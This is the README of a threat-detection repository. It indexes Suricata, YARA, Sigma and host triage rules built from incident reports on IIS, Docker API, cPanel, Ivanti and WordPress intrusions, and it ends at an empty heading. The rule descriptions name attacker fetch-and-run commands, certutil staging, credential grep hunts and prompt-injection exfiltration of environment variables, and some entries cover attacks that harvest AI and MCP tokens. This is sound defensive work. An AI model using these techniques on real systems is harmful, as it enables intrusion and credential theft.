# cyfar-detections

Detection rules from [cyfar.ca](https://cyfar.ca) engagement reports. Suricata, YARA, Sigma, and host-level hunt commands, with test fixtures for the network rules.

Each rule traces back to a specific engagement on the blog. The report has the context. The rules here are the deployable artifacts.

## Actors

- [Ten Operators, One Ivanti Sentry Command-Injection Endpoint](./actors/ten-operators-one-ivanti-sentry-command-injection-endpoint.md)
- [Self-Deleting After C2 Check-In: TDGate Delivery Commands Targeting Ivanti Sentry CVE-2026-10520](./actors/self-deleting-after-c2-check-in-tdgate-delivery-commands-targeting-ivanti.md)
- [TDGate's Operator Server, C2 Rotations, and Shared NemesIIS Sources](./actors/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.md)
- [TDGate Part 3: From IIS Attacks to Monero Mining and React2Shell](./actors/tdgate-part-3-from-iis-attacks-to-monero-mining-and-react2shell.md)
- [Self-Blocking Docker API Abuse Delivers the VoidLink DDoS-for-Hire Botnet](./actors/self-blocking-docker-api-abuse-delivers-the-voidlink-ddos-for-hire-botnet.md)
- [Cross-Service Credential Replay: Operator Targets Hypervisor Using Harvested LLM Endpoint Secrets](./actors/cross-service-credential-replay-operator-targets-hypervisor-using-harvested-llm.md)
- [n4d/NadMesh: C2-Coordinated Propagation System Weaponizes MCP](./actors/n4dnadmesh-c2-coordinated-propagation-system-weaponizes-mcp.md)
- [cPanel Exploit Attempt Uncovers Alfa Team Shell and AnonSec LPE Chain](./actors/cpanel-exploit-attempt-uncovers-alfa-team-shell-and-anonsec-lpe-chain.md)
- [Get Boated: Docker-Delivered Mirai-Linked Malware With EtherHiding C2](./actors/get-boated-docker-delivered-mirai-linked-malware-with-etherhiding-c2.md)
- [A Miner Was Only the First Clue: From Docker to Hermes and AdaptixC2](./actors/a-miner-was-only-the-first-clue-from-docker-to-hermes-and-adaptixc2.md)
- [The Pitboss Pipeline: NetScaler Log Poisoning and a FreeBSD Sliver Implant](./actors/the-pitboss-pipeline-netscaler-log-poisoning-and-a-freebsd-sliver-implant.md)
- [Scan, Exploit, Spread: Inside SafeNetv2](./actors/scan-exploit-spread-inside-safenetv2.md)
- [Highway to VShell: cPanel Cron Jobs, a Docker Upload, and SNOWLIGHT](./actors/highway-to-vshell-cpanel-cron-jobs-a-docker-upload-and-snowlight.md)
- [Before the Clipboard: A cogni WordPress Kit Feeding DPRK's Contagious Interview](./actors/cogni-cleaner-wordpress-clickfix-etherhiding.md)
- ["give me the mcp token": An ARTEX-Linked Operator Hunts Cloud and AI Keys](./actors/ai-agent-credential-hunter.md)
- [Four Ways to Stage One Implant: s1n-1.5 Against an Exposed Docker API](./actors/four-ways-to-stage-one-implant-s1n-1-5-against-an-exposed-docker-api.md)
- [NemesIIS Part 1 of 4: Paladin Loader, a Go RAT That Takes Its C2 From a Base Contract](./actors/nemesiis-part-1-of-4-paladin-loader-a-go-rat-that-takes-its-c2-from-a-base-contract.md)
- [NemesIIS Part 2 of 4: protokol-client, a P2P Bot That Runs XMRig](./actors/nemesiis-part-2-of-4-protokol-client-a-p2p-bot-that-runs-xmrig.md)
- [NemesIIS Part 3 of 4: Nebula.Implant, a Side-Loaded .NET RAT](./actors/nemesiis-part-3-of-4-nebulaimplant-a-side-loaded-net-rat.md)
- [NemesIIS Part 4 of 4: StageRunner, a Loader for an IIS Backdoor](./actors/nemesiis-part-4-of-4-stagerunner-a-loader-for-an-iis-backdoor.md)
- [WordPress Theme Editor Used to Send iPhones to Exploit Kits](./actors/wordpress-iphone-exploit-kit-loader.md)
- [NemesIIS Worm Ransomware: Intact Files Until December 25th](./actors/nemesiis-worm-ransomware-intact-files-until-december-25th.md)
- [Hacked IIS Servers Send InternalTool2M Ransomware Through NemesIIS](./actors/hacked-iis-servers-send-internaltool2m-ransomware-through-nemesiis.md) (report not yet published)
- [hcons: A SOCKS Proxy Kit for Windows, Linux and NetScaler](./actors/hcons-a-socks-proxy-kit-for-windows-linux-and-netscaler.md) (report not yet published)

## What's in here

```
suricata/          .rules files, one per engagement
yara/              YARA rules for file-level detection
  misc/            YARA rules for samples with no engagement report
sigma/             Sigma rules for process, registry, file, image-load, PowerShell, DNS, proxy and IIS logs
semgrep/           Semgrep/Opengrep rules for source code
  misc/            Rules for samples with no engagement report
host/              Shell and PowerShell hunt scripts for post-compromise triage
tools/             Investigation tools, such as the EtherHiding contract extractor and inspector (see tools/README.md)
tests/
  fixtures/        YAML test cases (positive + negative) per Suricata rule
  benign-corpus/   Normal-traffic specs for false positive testing
  host/            Tests for the PowerShell host script (mocked cmdlets)
  tools/           Offline tests for the investigation tools
  sigma/           Sigma fixtures, benign events and field mappings
  yara/            YARA fixtures and yara_validate.py, the runner that scans them
  validate.py      Test runner: builds pcaps, replays through Suricata, checks SIDs
  benign_check.py  FP checker: runs all rules against the benign corpus
  craft_pcap.py    Generates pcaps from YAML specs
  eve.py           Reads eve.json and decides whether the traffic was parsed (INVALID check)
  suricata_config.py  The suricata.yaml shared by validate.py and benign_check.py
  Dockerfile       Suricata 8.0.x container for the runner (pinned by digest)
```

## Current rules

### Ivanti Sentry CVE-2026-10520

[Ten Operators, One Ivanti Sentry Command-Injection Endpoint](https://cyfar.ca/engagements/ten-operators-one-ivanti-sentry-command-injection-endpoint)

Actor page: [actors/ten-operators-one-ivanti-sentry-command-injection-endpoint.md](./actors/ten-operators-one-ivanti-sentry-command-injection-endpoint.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/ivanti-sentry-cve-2026-10520.rules` | Suricata | 2 (pre-auth MICS handleMessage `commandexec` body, any external handleMessage POST) |
| `yara/ivanti-sentry-cve-2026-10520.yar` | YARA | 2 (JSP + PHP webshell) |
| `host/ivanti-sentry-cve-2026-10520.sh` | Host | 1 (UID-0 backdoor, webshells including backdated and `.jspx` files, history clearing, `authorized_keys` and the implanted key, miner persistence) |

### TDGate delivered through Ivanti Sentry CVE-2026-10520

[Self-Deleting After C2 Check-In: TDGate Delivery Commands Targeting Ivanti Sentry CVE-2026-10520](https://cyfar.ca/engagements/self-deleting-after-c2-check-in-tdgate-delivery-commands-targeting-ivanti)

Actor page: [actors/self-deleting-after-c2-check-in-tdgate-delivery-commands-targeting-ivanti.md](./actors/self-deleting-after-c2-check-in-tdgate-delivery-commands-targeting-ivanti.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/ivanti-sentry-cve-2026-10520.rules` | Suricata | 1 shared MICS command-execution rule |
| `suricata/tdgate-ivanti-sentry-rust-agent.rules` | Suricata | 5 (WebSocket gate/tunnel, fake local SNI, cleartext handshake, C2/delivery SNI, plain-HTTP delivery Host; the SNI and Host rules also cover the Part 2 domains) |
| `yara/tdgate-ivanti-sentry-rust-agent.yar` | YARA | 3 (configured build, family behavior, build environment; Linux ELF and Windows PE) |
| `sigma/tdgate-ivanti-sentry-rust-agent-delivery.yml` | Sigma | 1 (delivery commands or temporary-path launch) |
| `sigma/tdgate-ivanti-sentry-rust-agent-miner.yml` | Sigma | 1 (miner launch, installer, and masquerade commands) |
| `host/tdgate-ivanti-sentry-rust-agent.sh` | Host | 1 fail-loud Linux triage script (refuses to run outside the host PID and mount namespaces) |

The shared MICS rule is counted under the earlier Ivanti Sentry report in the repository totals.

### TDGate operator server, Windows and PHP builds, and the NemesIIS overlap

[TDGate's Operator Server, C2 Rotations, and Shared NemesIIS Sources](https://cyfar.ca/engagements/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources)

Actor page: [actors/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.md](./actors/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.rules` | Suricata | 20 (Cloudflare bootstrap, tunnel and bucket hostnames over TLS SNI, HTTP Host and DNS, `/httpsGate` and `/poolGate` requests, loader stage beacons, `/r/ok_` and `/hit` callbacks, `/dl/` and `/assets/` fetches, inbound delivery commands in the body, URI, headers and Cookie, inbound `TD_PROJ=<label> sh` delivery commands in the same four places, operator-server loader URLs in a request body, the path token inside a Base64 blob next to `base64 -d`, operator-domain DNS lookups, operator-server downloads) |
| `yara/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.yar` | YARA | 7 (HTTPS gate fallback, pool and bootstrap slots, Windows PE, PHP edition stub and decoded form, Linux shell loaders including the October direct dropper and the Base64-wrapped December 11th loader, PowerShell loader in ASCII or UTF-16 text) |
| `sigma/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources-linux-persistence.yml` | Sigma | 1 (cron watchdog, crontab installer, `.tdins.sh` and `.td-agent` commands) |
| `sigma/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources-linux-files.yml` | Sigma | 1 (`.td-agent`, `.tdins.sh`, `.td.log`, lock, host-UUID and `.dsync_rs` host-ID files, `/etc/cron.d/0hourly-sysstat`) |
| `sigma/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources-windows-agent-launch.yml` | Sigma | 1 (temp-path agent launch with `--bypass` or `--nosb`, ProgramData miner helper) |
| `sigma/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources-windows-iis-delivery.yml` | Sigma | 1 (`w3wp.exe` shells, `'-f[char]47` loader, `certutil` staging) |
| `sigma/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources-windows-powershell.yml` | Sigma | 1 (PowerShell script blocks that fetch the agent from R2 or start `svchost.exe` or `tdx.exe` with `--bypass` or `--nosb`) |
| `host/tdgates-operator-server-c2-rotations-and-shared-nemesiis-sources.ps1` | Host | 1 read-only Windows and IIS triage script (processes, temp, web-root and miner files, autostarts, indicator connections and DNS cache, optional event log search) |

Part 2 also extends these Part 1 artifacts, which stay in the Part 1 files and are counted under Part 1: Suricata SIDs `1000876001` (`token` and `id` query parameters in any order), `1000876004` and `1000876005` (new domains), the three YARA rules (Windows PE builds), the Linux delivery Sigma rule (untagged `/dl/`, `/assets/`, operator addresses, the December 11th R2 bucket, pipes into `TD_PROJ=<label> sh`, `chmod` of `/tmp/.ia` or `.td-agent`, `.td-agent`), and the Linux triage script (`.td-agent`, `.tdins.sh`, `--bypass` processes, cron entries, `/etc/hosts` pin).

### TDGate Part 3: infected servers

[TDGate Part 3: From IIS Attacks to Monero Mining and React2Shell](https://cyfar.ca/engagements/tdgate-part-3-from-iis-attacks-to-monero-mining-and-react2shell)

Actor page: [actors/tdgate-part-3-from-iis-attacks-to-monero-mining-and-react2shell.md](./actors/tdgate-part-3-from-iis-attacks-to-monero-mining-and-react2shell.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/tdgate-part3-infected-servers.rules` | Suricata | 3 (two Cloudflare Workers accounts over TLS SNI and DNS, Windows installer status report) |
| `yara/tdgate-part3-infected-servers.yar` | YARA | 2 (Linux miner loader, PowerShell service installer) |
| `sigma/tdgate-part3-infected-servers-windows-persistence.yml` | Sigma | 1 (`TdSvcM` and `WnPcjtwoe` tasks and Run value, `tdsvc.exe` launch, Windows miner launch) |
| `host/tdgate-part3-infected-servers.sh` | Host | 1 read-only Linux triage script (agent, miner and attack tool, cron, NZBGet, Deluge, ZoneMinder) |

### VoidLink DDoS-for-hire botnet + Docker Engine API abuse

[Self-Blocking Docker API Abuse Delivers the VoidLink DDoS-for-Hire Botnet](https://cyfar.ca/engagements/self-blocking-docker-api-abuse-delivers-the-voidlink-ddos-for-hire-botnet)

Actor page: [actors/self-blocking-docker-api-abuse-delivers-the-voidlink-ddos-for-hire-botnet.md](./actors/self-blocking-docker-api-abuse-delivers-the-voidlink-ddos-for-hire-botnet.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/voidlink-ddos-botnet-docker-abuse.rules` | Suricata | 14 (Docker API abuse, host escape through `Binds` or `Mounts`, C2 enrollment, binary download, bootstrap fetch) |
| `yara/voidlink-ddos-botnet-docker-abuse.yar` | YARA | 4 (DockerPwn persistence script, VoidLink fleet agent, bootstrap dropper, libhide rootkit) |
| `host/voidlink-ddos-botnet-docker-abuse.sh` | Host | 8 (SSH markers, systemd overrides, rootkit hooks, on-disk artifacts) |

### Cross-service credential replay

[Cross-Service Credential Replay: Operator Targets Hypervisor Using Harvested LLM Endpoint Secrets](https://cyfar.ca/engagements/cross-service-credential-replay-operator-targets-hypervisor-using-harvested-llm)

Actor page: [actors/cross-service-credential-replay-operator-targets-hypervisor-using-harvested-llm.md](./actors/cross-service-credential-replay-operator-targets-hypervisor-using-harvested-llm.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/cross-service-credential-replay.rules` | Suricata | 1 (prompt injection env-var exfil) |

### n4d/NadMesh MCP propagation worm

[n4d/NadMesh: C2-Coordinated Propagation System Weaponizes MCP](https://cyfar.ca/engagements/n4dnadmesh-c2-coordinated-propagation-system-weaponizes-mcp)

Actor page: [actors/n4dnadmesh-c2-coordinated-propagation-system-weaponizes-mcp.md](./actors/n4dnadmesh-c2-coordinated-propagation-system-weaponizes-mcp.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/n4d-mcp-worm.rules` | Suricata | 4 (n4d client MCP initialize, Unicode-escaped JSON-RPC method name, C2 and cdnorigin agent download) |
| `yara/n4d-mcp-worm.yar` | YARA | 5 (unpacked agent, watchdog, updater, login hook, SSH key) |
| `host/n4d-mcp-worm.sh` | Host | 4 (node-ID + binary self-copies, login hook, SSH key, cron updater) |

The packed agent (UPX + garble) has no dedicated rule: on disk it is indistinguishable from any other UPX-packed Go binary. Detect packing generically, unpack with `upx -d`, then apply `CYFAR_MALWARE_n4d_Agent_Unpacked`.

### cPanel/WHM Alfa Team Shell

[cPanel Exploit Attempt Uncovers Alfa Team Shell and AnonSec LPE Chain](https://cyfar.ca/engagements/cpanel-exploit-attempt-uncovers-alfa-team-shell-and-anonsec-lpe-chain)

Actor page: [actors/cpanel-exploit-attempt-uncovers-alfa-team-shell-and-anonsec-lpe-chain.md](./actors/cpanel-exploit-attempt-uncovers-alfa-team-shell-and-anonsec-lpe-chain.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/cpanel-alfa-team-shell.rules` | Suricata | 2 (CVE-2026-41940 line-break injection in the Basic authorization credential, WHM JSON/XML-API `scripts/exec` request) |
| `yara/cpanel-alfa-team-shell.yar` | YARA | 1 (Alfa Team Shell 4.1 Tesla source or Base64 wrapper) |

### Boatnet Docker-delivered bot with EtherHiding C2

[Get Boated: Docker-Delivered Mirai-Linked Malware With EtherHiding C2](https://cyfar.ca/engagements/get-boated-docker-delivered-mirai-linked-malware-with-etherhiding-c2)

Actor page: [actors/get-boated-docker-delivered-mirai-linked-malware-with-etherhiding-c2.md](./actors/get-boated-docker-delivered-mirai-linked-malware-with-etherhiding-c2.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/boatnet-docker-etherhiding.rules` | Suricata | 2 (Docker API archive upload into a host-mounted path, Boatnet execution argument in a Docker API request) |
| `yara/boatnet-docker-etherhiding.yar` | YARA | 2 (UPX-packed build with the trailing suffix, unpacked build) |
| `host/boatnet-docker-etherhiding.sh` | Host | 1 (drop and lock paths, installed binaries by marker, systemd and cron persistence, kworker masquerade) |

### Hermes plugin and AdaptixC2 delivered through the Docker API

[A Miner Was Only the First Clue: From Docker to Hermes and AdaptixC2](https://cyfar.ca/engagements/a-miner-was-only-the-first-clue-from-docker-to-hermes-and-adaptixc2)

Actor page: [actors/a-miner-was-only-the-first-clue-from-docker-to-hermes-and-adaptixc2.md](./actors/a-miner-was-only-the-first-clue-from-docker-to-hermes-and-adaptixc2.md)

| File | Type | Rules |
|------|------|-------|
| `yara/docker-hermes-adaptixc2.yar` | YARA | 3 (Hermes internal console plugin, AdaptixC2 Gopher encrypted profile, AdaptixC2 Gopher agent by its Go handler names) |
| `host/docker-hermes-adaptixc2.sh` | Host | 1 (hermes-internal binary and unit, plugin directories including `/opt/data` and Docker volumes, any plugin that exposes a shell route, `kworker` masquerade by process title, miner placements, credential stealer output, cron by content) |

The report's Suricata rule is SID 1000231001, listed in the VoidLink section above.

### Citrix NetScaler CVE-2026-88771

[The Pitboss Pipeline: NetScaler Log Poisoning and a FreeBSD Sliver Implant](https://cyfar.ca/engagements/the-pitboss-pipeline-netscaler-log-poisoning-and-a-freebsd-sliver-implant)

Actor page: [actors/the-pitboss-pipeline-netscaler-log-poisoning-and-a-freebsd-sliver-implant.md](./actors/the-pitboss-pipeline-netscaler-log-poisoning-and-a-freebsd-sliver-implant.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/netscaler-cve-2026-88771.rules` | Suricata | 6 (Pitboss log poisoning in the request body and request headers, INDEX log smuggling in request headers, pylrk[.]cc DNS lookup and TLS SNI) |
| `yara/netscaler-cve-2026-88771.yar` | YARA | 2 (FreeBSD Sliver implant, shell loader) |
| `host/netscaler-cve-2026-88771.sh` | Host | 1 (dropped files, web server handler changes, INDEX marker in access logs, loader files and boot entry) |

### SafeNetv2 Go multi-exploit worm

[Scan, Exploit, Spread: Inside SafeNetv2](https://cyfar.ca/engagements/scan-exploit-spread-inside-safenetv2)

Actor page: [actors/scan-exploit-spread-inside-safenetv2.md](./actors/scan-exploit-spread-inside-safenetv2.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/safenet-multi-exploit-worm.rules` | Suricata | 5 (CVE-2025-55182 RCE oracle request, CVE-2025-55182 Node.js dropper deployment, CVE-2025-55182 Flight gadget chain, SafeNetv2 dropper environment hand-off, forged JFrog Artifactory empty-hash-kid JOIN JWT) |
| `yara/safenet-multi-exploit-worm.yar` | YARA | 1 (SafeNetv2 `safenet/client` Go worm ELF across amd64, 386, and arm64) |
| `host/safenet-multi-exploit-worm.sh` | Host | 1 (candidate temporary and process working directories, `SAFENET_*` environment keys, TCP/10001 sockets) |

### cPanel CVE-2026-41940, Docker API upload, SNOWLIGHT, and VShell 4.9.3

[Highway to VShell: cPanel Cron Jobs, a Docker Upload, and SNOWLIGHT](https://cyfar.ca/engagements/highway-to-vshell-cpanel-cron-jobs-a-docker-upload-and-snowlight)

Actor page: [actors/highway-to-vshell-cpanel-cron-jobs-a-docker-upload-and-snowlight.md](./actors/highway-to-vshell-cpanel-cron-jobs-a-docker-upload-and-snowlight.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/snowlight-vshell-access-cluster.rules` | Suricata | 8 (cPanel CVE-2026-41940 Basic Auth CR/LF session injection, cPanel JSON-API Cron `add_line` stager persistence, `/slw` architecture selector request, SNOWLIGHT stage request, Docker API stageless download command; cPanel Cron `add_line` stager in a POST body, JSON Unicode-escaped Docker container command, VShell stageless download parameters in a Docker container command) |
| `yara/snowlight-vshell-access-cluster.yar` | YARA | 4 (Base64-wrapped `/slw` shell loader, `/slw` shell loader, SNOWLIGHT ELF loader (WebSocket and TCP builds) across amd64/386/arm64/armv7, decoded VShell 4.9.3 builds sharing the 20,480-byte AES-128-CBC configuration blob) |
| `sigma/snowlight-vshell-access-cluster-cron.yml` | Sigma | 1 (curl or wget fetch of `/slw` or `/slt`, `RCEOK` cron probe, stage URL, `<8-hex>ws` and `<8-hex>tcp` loader names) |
| `host/snowlight-vshell-access-cluster.sh` | Host | 1 (memfd-backed processes other than runc and kernel-thread-named processes, `<8-hex>ws`/`<8-hex>tcp` loader files, line-break-injected cPanel session files, crontab and `add_line` checks) |

### WordPress cogni-cleaner ClickFix kit, Polygon EtherHiding, and VantageSync collector

[Before the Clipboard: A cogni WordPress Kit Feeding DPRK's Contagious Interview](https://cyfar.ca/engagements/before-the-clipboard-a-cogni-wordpress-kit-feeding-dprks-contagious-interview)

Actor page: [actors/cogni-cleaner-wordpress-clickfix-etherhiding.md](./actors/cogni-cleaner-wordpress-clickfix-etherhiding.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/cogni-cleaner-wordpress-clickfix-etherhiding.rules` | Suricata | 7 (`lsc_cogni_*` AJAX action in the URL query, WordPress self-update/upload-lock AJAX, Polygon contract `eth_call` pairs, `VantageSync` HTTP check-in, Stage 6 `/download-*` module fetches, `/api/mmc/*` wallet patcher routes, and private QuikNode Polygon RPC TLS SNI) |
| `yara/cogni-cleaner-wordpress-clickfix-etherhiding.yar` | YARA | 5 (unpacked `cogni-cleaner` WordPress plugin/MU/JS files across contract rotations, native x64 `HarborSync`/`VantageSync` `hbsync.exe`/`hbcore.dll`/`hbscan.dll` collector suite, `abe_payload.dll` COM helper, macOS Swift `mac-clipwatcher`, and forged VS Code `package.json` `"sessions"` Stage 5 C2 responses) |
| `sigma/cogni-cleaner-wordpress-clickfix-etherhiding-node-rt.yml` | Sigma | 1 (Windows `process_creation` for `\rt\w.cmd`, `\rt\h.vbs`, or `node.exe` running `\rt\d.js --source=`) |
| `sigma/cogni-cleaner-wordpress-clickfix-etherhiding-vantagesync-run.yml` | Sigma | 1 (Windows `registry_set` Run key persistence for Stage 5 `CacheMaintTask`/`Agreegator` or `VantageSync` `--background`) |
| `sigma/cogni-cleaner-wordpress-clickfix-etherhiding-linux-autostart.yml` | Sigma | 1 (Linux `file_event` for `unixkernalloader.desktop`, `unixkernalloader/`, `.vs_cache/{main,key-agent}.js`, or `fz-resume-*.json`) |
| `host/cogni-cleaner-wordpress-clickfix-etherhiding.sh` | Host | 1 read-only POSIX shell WordPress root, MU-plugin, `wp-config.php` lock, SQL/HTTP log, and Linux/macOS `--endpoint-home` triage |

### Cloud and AI credential hunting through the Docker Engine API and MCP

["give me the mcp token": An ARTEX-Linked Operator Hunts Cloud and AI Keys](https://cyfar.ca/engagements/give-me-the-mcp-token-an-artex-linked-operator-hunts-cloud-and-ai-keys)

Actor page: [actors/ai-agent-credential-hunter.md](./actors/ai-agent-credential-hunter.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/ai-agent-credential-hunter.rules` | Suricata | 5 (Docker host-root and disguised bind mounts, Mounts/volume source paths, external host-escape settings, external MCP JSON-RPC initialize, external VolumesFrom) |
| `sigma/ai-agent-credential-hunter-grep.yml` | Sigma | 1 (grep-family search for cloud and model-provider credentials inside a container) |
| `sigma/ai-agent-credential-hunter-useragents.yml` | Sigma | 1 (recon and ARTEX tool User-Agents in proxy logs) |
| `sigma/ai-agent-credential-hunter-artex-files.yml` | Sigma | 1 (ARTEX install paths, task folders, and probe files) |
| `host/ai-agent-credential-hunter.sh` | Host | 1 read-only Linux triage script (Docker and Podman host-root mounts, host-escape settings, container diffs, daemon events, session markers) |

### s1n Linux implant delivered through the Docker Engine API

[Four Ways to Stage One Implant: s1n-1.5 Against an Exposed Docker API](https://cyfar.ca/engagements/four-ways-to-stage-one-implant-s1n-15-against-an-exposed-docker-api)

Actor page: [actors/four-ways-to-stage-one-implant-s1n-1-5-against-an-exposed-docker-api.md](./actors/four-ways-to-stage-one-implant-s1n-1-5-against-an-exposed-docker-api.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/s1n-docker-api-implant.rules` | Suricata | 8 (agent launch with `AGENT_CONF` and `agent.json`, heredoc agent config, staging folder, installer variable, installer drop path, base64 ELF through exec or create, operator egress check, hunting rule for TLS to IP-embedded sslip.io or nip.io names) |
| `yara/s1n-docker-api-implant.yar` | YARA | 2 (agent, collector, exploit module and installer source; PyInstaller builds) |
| `sigma/s1n-docker-api-implant-linux-persistence.yml` | Sigma | 1 (Linux `file_event` for the `systemd-resolved-helper` unit, install folders, keeper and autostart files) |
| `sigma/s1n-docker-api-implant-linux-process.yml` | Sigma | 1 (Linux `process_creation` for unit commands, installer `C2_*` overrides and agent launches) |
| `host/s1n-docker-api-implant.sh` | Host | 1 read-only POSIX shell Linux triage script (units, install folders, agent config and state, persistence entries, shell interceptor blocks, `systemd-resolvd` processes, Docker and Podman containers) |

### NemesIIS Part 1: Paladin Loader with a Base-contract C2

[NemesIIS Part 1 of 4: Paladin Loader, a Go RAT That Takes Its C2 From a Base Contract](https://cyfar.ca/engagements/nemesiis-part-1-of-4-paladin-loader-a-go-rat-that-takes-its-c2-from-a-base)

Actor page: [actors/nemesiis-part-1-of-4-paladin-loader-a-go-rat-that-takes-its-c2-from-a-base-contract.md](./actors/nemesiis-part-1-of-4-paladin-loader-a-go-rat-that-takes-its-c2-from-a-base-contract.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/paladin-loader-nemesiis.rules` | Suricata | 3 (cookieless `String.Concat` download command, Go WebSocket tunnel after a CDN redirect, ip-api country lookup with the two-part `curl/8.0` User-Agent) |
| `yara/paladin-loader-nemesiis.yar` | YARA | 7 (VaultConnect EXE build, SecureLink DLL build, watchdog build `fa432b5a`, Go agent family, Base contract lookup, `wdcore` watchdog DLL under any one-byte XOR key, PowerShell stager) |
| `sigma/paladin-loader-nemesiis-rundll32-start.yml` | Sigma | 1 (rundll32 `Start` on a `wdcore` DLL) |
| `sigma/paladin-loader-nemesiis-run-key.yml` | Sigma | 1 (rundll32 `,Start` command in a Run or Environment value) |
| `sigma/paladin-loader-nemesiis-base-rpc-dns.yml` | Sigma | 1 (hunting: non-browser process resolving the public Base RPC name) |
| `host/paladin-loader-nemesiis.ps1` | Host | 1 read-only Windows triage script (watchdog and build processes and modules, files, install folders, services, tasks, Run and Environment values, uninstall entry, credential config files, C2 names and connections) |

### NemesIIS Part 2: protokol-client and its Monero miner

[NemesIIS Part 2 of 4: protokol-client, a P2P Bot That Runs XMRig](https://cyfar.ca/engagements/nemesiis-part-2-of-4-protokol-client-a-p2p-bot-that-runs-xmrig)

Actor page: [actors/nemesiis-part-2-of-4-protokol-client-a-p2p-bot-that-runs-xmrig.md](./actors/nemesiis-part-2-of-4-protokol-client-a-p2p-bot-that-runs-xmrig.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/protokol-client-nemesiis.rules` | Suricata | 5 (stager fetch of `w32` or `w64` under a 20-character path token, DNS lookups under four discovery domains) |
| `yara/protokol-client-nemesiis.yar` | YARA | 5 (December `w32` build as delivered and after its runtime rewrite, masked ChaCha20 constant, decrypted `protokol` strings, hunting for XOR-masked crypto constants, PowerShell stager) |
| `sigma/protokol-client-nemesiis-windows-iis-delivery.yml` | Sigma | 1 (`w3wp.exe` children that download or read Defender detections) |
| `sigma/protokol-client-nemesiis-windows-restart-loop.yml` | Sigma | 1 (hidden PowerShell loop that restarts the bot, started through WMI) |
| `sigma/protokol-client-nemesiis-windows-files.yml` | Sigma | 1 (install, lock and miner files) |
| `sigma/protokol-client-nemesiis-windows-registry.yml` | Sigma | 1 (Run value `protokol`, service keys, values pointing at `protokol-client.exe`) |
| `sigma/protokol-client-nemesiis-windows-miner-launch.yml` | Sigma | 1 (`pk-r.exe` launch or `pk-c.json` configuration) |
| `host/protokol-client-nemesiis.ps1` | Host | 1 read-only Windows triage script (files, state files, Run values in every user hive, services, WinRing0 driver service, miner process, `dd1.txt`) |

### NemesIIS Part 3: Nebula.Implant side-loaded through rollback.exe

[NemesIIS Part 3 of 4: Nebula.Implant, a Side-Loaded .NET RAT](https://cyfar.ca/engagements/nemesiis-part-3-of-4-nebulaimplant-a-side-loaded-net-rat)

Actor page: [actors/nemesiis-part-3-of-4-nebulaimplant-a-side-loaded-net-rat.md](./actors/nemesiis-part-3-of-4-nebulaimplant-a-side-loaded-net-rat.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/nebula-implant-nemesiis.rules` | Suricata | 3 (NemesIIS request that writes a file from the `X-F` and `X-D` headers, fallback archive download over HTTP, C2 certificate name) |
| `yara/nebula-implant-nemesiis.yar` | YARA | 2 (patched `unbcl.dll` loader, implant and plugin contract in memory) |
| `sigma/nebula-implant-nemesiis-windows-iis-log.yml` | Sigma | 1 (NemesIIS file write or size check in the IIS log) |
| `sigma/nebula-implant-nemesiis-windows-iis-worker-script.yml` | Sigma | 1 (`.ps1` file created by `w3wp.exe`) |
| `sigma/nebula-implant-nemesiis-windows-dropper-script.yml` | Sigma | 1 (PowerShell script block of the dropper) |
| `sigma/nebula-implant-nemesiis-windows-rollback-start.yml` | Sigma | 1 (`rollback.exe` started outside Windows Setup) |
| `sigma/nebula-implant-nemesiis-windows-unbcl-sideload.yml` | Sigma | 1 (`unbcl.dll` loaded without a valid signature) |
| `sigma/nebula-implant-nemesiis-windows-identity-files.yml` | Sigma | 1 (`ServerId` and `settings.dat` creation) |
| `host/nebula-implant-nemesiis.ps1` | Host | 1 read-only Windows triage script (dropper scripts, staging folder, identity files, processes and modules, Startup shortcuts, connections) |

### NemesIIS Part 4: StageRunner and the PersistMod IIS module

[NemesIIS Part 4 of 4: StageRunner, a Loader for an IIS Backdoor](https://cyfar.ca/engagements/nemesiis-part-4-of-4-stagerunner-a-loader-for-an-iis-backdoor)

Actor page: [actors/nemesiis-part-4-of-4-stagerunner-a-loader-for-an-iis-backdoor.md](./actors/nemesiis-part-4-of-4-stagerunner-a-loader-for-an-iis-backdoor.md)

| File | Type | Rules |
|------|------|-------|
| `suricata/stagerunner-nemesiis.rules` | Suricata | 5 (request with both PersistMod command headers, which needs TLS inspection or plain HTTP; DNS query and TLS server name for the download and upload domains, which need no decryption) |
| `yara/stagerunner-nemesiis.yar` | YARA | 3 (StageRunner loader, PersistMod IIS module, modified PrintSpoofer that installs it) |
| `sigma/stagerunner-nemesiis-temp-aspnet-process.yml` | Sigma | 1 (program started from `Temporary ASP.NET Files`) |
| `sigma/stagerunner-nemesiis-windows-files.yml` | Sigma | 1 (Windows `file_event` for `PSf.exe`, `loot`, `PersistMod.dll`, or a `web.config` written from the compile folder) |
| `sigma/stagerunner-nemesiis-domain-lookup.yml` | Sigma | 1 (Windows `dns_query` for the download and upload domains) |
| `sigma/stagerunner-nemesiis-iis-log.yml` | Sigma | 1 (IIS log path that calls `Reflection.Assembly.Load`) |
| `host/stagerunner-nemesiis.ps1` | Host | 1 read-only IIS triage script (module entries, `bin` DLLs, tool folder, running installer, ASP.NET's copy of a loaded module, cleared logs) |

### WordPress loader that sends iPhones to exploit kits

